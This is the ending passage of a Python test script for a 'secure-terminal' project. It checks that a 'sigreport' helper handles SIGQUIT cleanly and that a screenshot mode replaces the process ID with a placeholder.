    _srp.send_signal(_sig5.SIGQUIT)
    ok('SIGQUIT' in _srp.stdout.readline(), 'sigreport reports SIGQUIT')
    ok(_srp.wait(timeout=5) == 0, 'sigreport exits 0 on SIGQUIT (clean quit)')
finally:
    if _srp.poll() is None:
        _srp.kill()
        _srp.wait(timeout=5)

# --screenshot-deterministic (and the terminal's SECURE_TERMINAL_SHOT screenshot env)
# normalize the volatile PID in the ready line to a fixed placeholder, so a regenerated
# screenshot is byte-reproducible; the default still prints the real numeric PID.
import re as _re5              # noqa: E402


def _sr_ready(argv, env=None):
    proc = _sp5.Popen([_sr_bin] + argv, stdout=_sp5.PIPE, stderr=_sp5.STDOUT,
                      text=True, env=env)
    assert proc.stdout is not None               # stdout=PIPE -> never None
    try:
        return proc.stdout.readline()
    finally:
        proc.kill()
        proc.wait(timeout=5)


ok('PID [redacted] ready' in _sr_ready(['--screenshot-deterministic']),
   'sigreport --screenshot-deterministic normalizes the PID to a placeholder')
ok('PID [redacted] ready' in _sr_ready([], dict(_os5.environ, SECURE_TERMINAL_SHOT='1')),
   'sigreport under SECURE_TERMINAL_SHOT normalizes the PID (no flag needed)')
# Canary: with neither, the ready line carries the REAL numeric PID.
ok(_re5.search(r'PID \d+ ready',
               _sr_ready([], dict(_os5.environ, SECURE_TERMINAL_SHOT=''))) is not None,
   'sigreport default prints the real numeric PID')

# --- result -------------------------------------------------------------------
sys.stdout.write('secure-terminal-tests: %d passed, %d failed\n' % (PASS, FAIL))
sys.exit(0 if FAIL == 0 else 1)
